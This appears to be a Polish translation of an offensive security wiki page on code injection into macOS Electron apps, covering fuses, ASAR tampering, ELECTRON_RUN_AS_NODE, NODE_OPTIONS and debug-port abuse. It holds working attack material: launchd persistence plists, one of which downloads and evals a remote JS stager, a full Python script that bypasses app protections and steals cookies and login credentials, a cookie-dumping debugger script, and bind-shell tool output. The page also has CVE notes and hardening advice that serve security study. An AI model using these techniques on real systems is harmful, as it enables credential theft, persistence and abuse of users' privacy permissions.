# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>Wstrzykiwanie kodu do aplikacji Electron w systemie macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Podstawowe informacje

Jeśli nie wiesz, czym jest Electron, [**znajdziesz tutaj wiele informacji**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation). Na razie wystarczy wiedzieć, że Electron uruchamia **Node.js**.\
A Node.js ma pewne **parametry** i **zmienne środowiskowe** , których można użyć, aby **uruchomić inny kod** poza wskazanym plikiem.

Informacje o wymaganiu zapisu lokalnego dla różnych platform oraz ścieżkach ASAR i migawki V8 znajdziesz w artykule [Lokalne wstrzykiwanie kodu i modyfikowanie migawki w Electronie](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md).

### <span class="translation-source-anchor" id="electron-fuses"></span>Bezpieczniki Electron

[**Electron Fuses**](https://www.electronjs.org/docs/latest/tutorial/fuses) to ustawienia kompilacji w pliku binarnym Electron. Kontrolują opcjonalne funkcje środowiska uruchomieniowego i ładowanie kodu aplikacji. Ich ochrona zależy od konfiguracji spakowanej aplikacji.<sup>[[1]](#references)</sup>

- **`RunAsNode`**: Po wyłączeniu uniemożliwia użycie zmiennej środowiskowej **`ELECTRON_RUN_AS_NODE`** do wstrzykiwania kodu.
- **`EnableNodeCliInspectArguments`**: Po wyłączeniu parametry takie jak `--inspect` i `--inspect-brk` są ignorowane. Zapobiega to wstrzykiwaniu kodu w ten sposób.
- **`EnableEmbeddedAsarIntegrityValidation`**: Włącza **weryfikację w środowisku uruchomieniowym Electron** pliku `app.asar`, a nie kontrolę podpisu archiwum w systemie macOS. Electron weryfikuje jego nagłówek względem skrótu podanego podczas pakowania i kończy działanie, jeśli oczekiwany skrót nie istnieje lub jest niezgodny.<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`**: Ogranicza wyszukiwanie punktu wejścia aplikacji do pliku **`app.asar`**, usuwając mechanizmy zapasowe **`app`** i **`default_app.asar`** . W połączeniu z kontrolą integralności ASAR chroni to ścieżkę wyszukiwania kodu aplikacji. Nie stanowi to gwarancji obejmującej wszystkie mechanizmy ładowania kodu w środowisku uruchomieniowym.<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`**: Po włączeniu proces przeglądarki używa pliku `browser_v8_context_snapshot.bin` jako migawki V8.

Inny interesujący bezpiecznik, który nie zapobiega wstrzykiwaniu kodu:

- **EnableCookieEncryption**: Po włączeniu plikowy magazyn plików cookie jest szyfrowany z użyciem kluczy kryptograficznych systemu operacyjnego.

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>Sprawdzanie bezpieczników Electron

Te **flagi można sprawdzić** w aplikacji za pomocą:

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>Modyfikowanie bezpieczników Electron

Jak wspomniano w [**dokumentacji**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode), konfiguracja **bezpieczników Electron** jest zapisana w **pliku binarnym Electron** , w którym znajduje się ciąg znaków **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`**.<sup>[[1]](#references)</sup>

W aplikacjach macOS zazwyczaj znajduje się on w `application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

Możesz wczytać ten plik w [https://hexed.it/](https://hexed.it/) i wyszukać poprzedni ciąg. Po tym ciągu zobaczysz w kodzie ASCII cyfrę „0” lub „1”, wskazującą, czy każdy bezpiecznik jest wyłączony, czy włączony. Wystarczy zmodyfikować kod szesnastkowy (`0x30` to `0`, a `0x31` to `1`), aby **zmienić wartości bezpieczników**.

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

Pamiętaj, że próba **nadpisania** pliku binarnego **`Electron Framework`** w aplikacji po zmodyfikowaniu tych bajtów sprawi, że aplikacja nie będzie działać.

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>RCE przez dodanie kodu do aplikacji Electron

Aplikacja Electron może korzystać z **zewnętrznych plików JS/HTML** , więc atakujący może wstrzyknąć do nich kod, którego podpis nie zostanie sprawdzony, i wykonać dowolny kod w kontekście aplikacji.

> [!CAUTION]
> Obecnie istnieją jednak 2 ograniczenia:
>
> - Uprawnienie **`kTCCServiceSystemPolicyAppBundles`** jest **wymagane** do modyfikacji aplikacji, więc domyślnie nie jest to już możliwe.
> - **`EnableEmbeddedAsarIntegrityValidation`** i **`OnlyLoadAppFromAsar`** to ustawienia w **pliku binarnym Electron**, a nie właściwości archiwum ASAR. Oba ustawienia są **domyślnie wyłączone** w Electron. Wydawca aplikacji musi je włączyć podczas pakowania; sprawdź faktyczną kompilację, zamiast zakładać, że są włączone.<sup>[[1]](#references)</sup>
>
> Co jeszcze bardziej komplikuje tę ścieżkę ataku (lub ją uniemożliwia).

Pamiętaj, że można obejść wymóg uprawnienia **`kTCCServiceSystemPolicyAppBundles`** , kopiując aplikację do innego katalogu (np. **`/tmp`**) i zmieniając nazwę folderu **`app.app/Contents`** na **`app.app/NotCon`**, **modyfikując** plik **asar** i dodając do niego **złośliwy** kod, zmieniając nazwę folderu z powrotem na **`app.app/Contents`** i uruchamiając aplikację.<sup>[[5]](#references)</sup>

Możesz wypakować kod z pliku asar za pomocą:

```bash
npx asar extract app.asar app-decomp
```

A po jego zmodyfikowaniu spakować go ponownie za pomocą:

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>RCE z ELECTRON_RUN_AS_NODE

Zgodnie z [**dokumentacją**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node), jeśli ta zmienna środowiskowa jest ustawiona, proces zostanie uruchomiony jako zwykły proces Node.js.<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> Jeśli bezpiecznik **`RunAsNode`** jest wyłączony, zmienna środowiskowa **`ELECTRON_RUN_AS_NODE`** zostanie zignorowana, więc to nie zadziała.

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>Wstrzyknięcie z plist aplikacji

Jak [**zaproponowano tutaj**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/), możesz nadużyć tej zmiennej środowiskowej w pliku plist, aby utrzymać trwały dostęp:<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>RCE z użyciem `NODE_OPTIONS`

Możesz zapisać ładunek w innym pliku i go uruchomić:

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> Jeśli bezpiecznik **`EnableNodeOptionsEnvironmentVariable`** jest **wyłączony**, aplikacja **zignoruje** zmienną środowiskową **NODE_OPTIONS** podczas uruchamiania, chyba że ustawiono zmienną środowiskową **`ELECTRON_RUN_AS_NODE`** , która również zostanie **zignorowana** , jeśli bezpiecznik **`RunAsNode`** jest wyłączony.
>
> Jeśli nie ustawisz **`ELECTRON_RUN_AS_NODE`** , pojawi się **błąd**: `Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>Wstrzyknięcie z plist aplikacji

Możesz nadużyć tej zmiennej środowiskowej w pliku plist, aby utrzymać trwałość, dodając następujące klucze:

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>RCE przez inspekcję

Według [**tego**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f), jeśli uruchomisz aplikację Electron z flagami takimi jak **`--inspect`**, **`--inspect-brk`** i **`--remote-debugging-port`**, zostanie otwarty **port debugowania** , z którym możesz się połączyć (na przykład z poziomu Chrome pod adresem `chrome://inspect`), a następnie **wstrzyknąć do niego kod** lub nawet uruchomić nowe procesy.<sup>[[7]](#references)</sup>\
Na przykład:

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

W [**tym wpisie na blogu**](https://hackerone.com/reports/1274695) wykorzystano tę funkcję debugowania, aby nakłonić bezgłową przeglądarkę Chrome do **pobierania dowolnych plików w dowolnych lokalizacjach**.<sup>[[8]](#references)</sup>

> [!TIP]
> Jeśli aplikacja ma własny sposób sprawdzania, czy ustawiono zmienne środowiskowe lub parametry, takie jak `--inspect`, możesz spróbować **ominąć** to sprawdzenie w czasie działania, używając argumentu `--inspect-brk`, który **zatrzyma wykonywanie** na początku uruchamiania aplikacji i pozwoli wykonać obejście zabezpieczenia (na przykład przez nadpisanie argumentów lub zmiennych środowiskowych bieżącego procesu).

Poniższy przykład przedstawia atak, w którym monitorowanie i uruchomienie aplikacji z parametrem `--inspect-brk` pozwoliło ominąć zastosowane w niej własne zabezpieczenie (przez nadpisanie parametrów procesu i usunięcie `--inspect-brk`), a następnie wstrzyknąć ładunek JS w celu zrzucenia plików cookie i danych uwierzytelniających z aplikacji:

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> Jeśli bezpiecznik **`EnableNodeCliInspectArguments`** jest wyłączony, aplikacja będzie **ignorować parametry Node** (takie jak `--inspect`) podczas uruchamiania, chyba że ustawiono zmienną środowiskową **`ELECTRON_RUN_AS_NODE`** , która również zostanie **zignorowana** , jeśli bezpiecznik **`RunAsNode`** jest wyłączony.
>
> Można jednak nadal użyć **parametru Electron `--remote-debugging-port=9229`** , ale poprzedni ładunek nie zadziała przy uruchamianiu innych procesów.

Za pomocą parametru **`--remote-debugging-port=9222`** można wykraść pewne informacje z aplikacji Electron, takie jak **historia** (za pomocą żądań GET) lub **pliki cookie** przeglądarki (ponieważ są **odszyfrowywane** wewnątrz przeglądarki, a dostępny jest **punkt końcowy JSON** , który je udostępnia).

Dowiesz się, jak to zrobić, [**tutaj**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e) i [**tutaj**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f), a także jak użyć automatycznego narzędzia [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) lub prostego skryptu, takiego jak:<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>Wstrzyknięcie z plist aplikacji

Możesz nadużyć tej zmiennej środowiskowej w pliku plist, aby utrzymać trwałość, dodając następujące klucze:

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>Obejście TCC z wykorzystaniem starszych wersji

> [!TIP]
> Demon TCC w systemie macOS nie sprawdza wersji uruchamianej aplikacji. Jeśli więc **nie możesz wstrzyknąć kodu do aplikacji Electron** żadną z poprzednich metod, możesz pobrać starszą wersję aplikacji i wstrzyknąć do niej kod, ponieważ nadal będzie mieć uprawnienia TCC (chyba że uniemożliwi to pamięć podręczna zaufanych aplikacji).

## <span class="translation-source-anchor" id="run-non-js-code"></span>Uruchamianie kodu innego niż JS

Poprzednie techniki pozwolą uruchomić **kod JS w procesie aplikacji Electron**. Pamiętaj jednak, że **procesy potomne działają w tym samym profilu piaskownicy** co aplikacja nadrzędna i **dziedziczą jej uprawnienia TCC**.\
Dlatego jeśli chcesz nadużyć uprawnień, aby uzyskać na przykład dostęp do kamery lub mikrofonu, możesz po prostu **uruchomić inny plik binarny z poziomu procesu**.

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>Znane luki w zabezpieczeniach Electron na macOS (2023–2024)

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402 – obejście weryfikacji integralności ASAR

Electron ≤22.3.23 oraz różne przedpremierowe wersje 23–27 umożliwiały atakującemu z prawem zapisu do folderu `.app/Contents/Resources` obejście przełączników `embeddedAsarIntegrityValidation` **oraz** `onlyLoadAppFromAsar`. Błąd polegał na *niejednoznaczności typu pliku* w mechanizmie sprawdzania integralności, przez co spreparowany **katalog o nazwie `app.asar`** mógł zostać załadowany zamiast zweryfikowanego archiwum. W rezultacie dowolny kod JavaScript umieszczony w tym katalogu był wykonywany podczas uruchamiania aplikacji. Dlatego podatne były nawet aplikacje na macOS dostawców, którzy zastosowali się do wskazówek dotyczących wzmacniania zabezpieczeń i włączyli oba przełączniki.<sup>[[3]](#references)</sup>

Poprawione wersje Electron: **22.3.24**, **24.8.3**, **25.8.1**, **26.2.1** i **27.0.0-alpha.7**. Atakujący, którzy znajdą aplikację działającą na starszej wersji, mogą zastąpić `Contents/Resources/app.asar` własnym katalogiem i wykonać kod z uprawnieniami TCC aplikacji.<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>Grupa CVE z 2024 r. dotycząca „RunAsNode” / „enableNodeCliInspectArguments”

W styczniu 2024 r. seria CVE (CVE-2024-23738–CVE-2024-23743) zwróciła uwagę na to, że wiele aplikacji Electron jest dostarczanych z wciąż włączonymi przełącznikami **RunAsNode** i **EnableNodeCliInspectArguments** . Lokalny atakujący może więc ponownie uruchomić program ze zmienną środowiskową `ELECTRON_RUN_AS_NODE=1` lub flagami takimi jak `--inspect-brk`, aby przekształcić go w *ogólny* proces Node.js i przejąć wszystkie uprawnienia aplikacji do piaskownicy i TCC.<sup>[[4]](#references)</sup>

Chociaż zespół Electron zakwestionował ocenę „krytyczna” i zauważył, że atakujący i tak musi już mieć możliwość wykonywania kodu lokalnie, problem pozostaje istotny podczas działań po uzyskaniu dostępu, ponieważ zmienia każdy podatny pakiet Electron w plik binarny *wykorzystujący dostępne zasoby systemu* , który może na przykład odczytywać Kontakty, Zdjęcia lub inne poufne zasoby, do których aplikacja desktopowa otrzymała wcześniej dostęp.<sup>[[4]](#references)</sup>

Zalecenia dotyczące obrony od opiekunów Electron:<sup>[[4]](#references)</sup>

* Wyłącz przełączniki `RunAsNode` i `EnableNodeCliInspectArguments` w kompilacjach produkcyjnych.
* Jeśli aplikacja rzeczywiście potrzebuje pomocniczego procesu Node.js, zamiast ponownie włączać te przełączniki użyj nowszego API **UtilityProcess** . 

## <span class="translation-source-anchor" id="automatic-injection"></span>Automatyczne wstrzykiwanie

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

Narzędzia [**electroniz3r**](https://github.com/r3ggi/electroniz3r) można łatwo użyć do **wyszukiwania podatnych aplikacji Electron** zainstalowanych w systemie i wstrzykiwania do nich kodu. Narzędzie to próbuje wykorzystać technikę **`--inspect`** :<sup>[[5]](#references)</sup>

Trzeba skompilować je samodzielnie. Można użyć go w następujący sposób:

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Loki zaprojektowano do instalowania backdoorów w aplikacjach Electron przez zastępowanie plików JavaScript aplikacji plikami JavaScript Loki Command & Control.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Bezpieczniki Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [Wstrzykiwanie do macOS za pomocą frameworków firm trzecich — TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [Obejście integralności ASAR przez pomylenie typu pliku (GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] [Oświadczenie dotyczące CVE „runAsNode” — Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 — ELECTRONizacja prywatności w macOS — nowa broń w arsenale zespołu red team — Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [Zmienne środowiskowe | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Dlaczego aplikacje Electron nie mogą poufnie przechowywać twoich sekretów: opcja --inspect](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [Zgłoszenie HackerOne nr 1274695 — nadużycie debugowania Electron do pobierania dowolnych plików](https://hackerone.com/reports/1274695)
- [9] [Ręce w słoiku z ciastkami: zrzucanie ciasteczek za pomocą portu zdalnego debugera Chromium — SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [Diagnozowanie błędów zrzucania ciasteczek za pomocą zdalnego debugera Chromium — slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [Integralność ASAR — Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
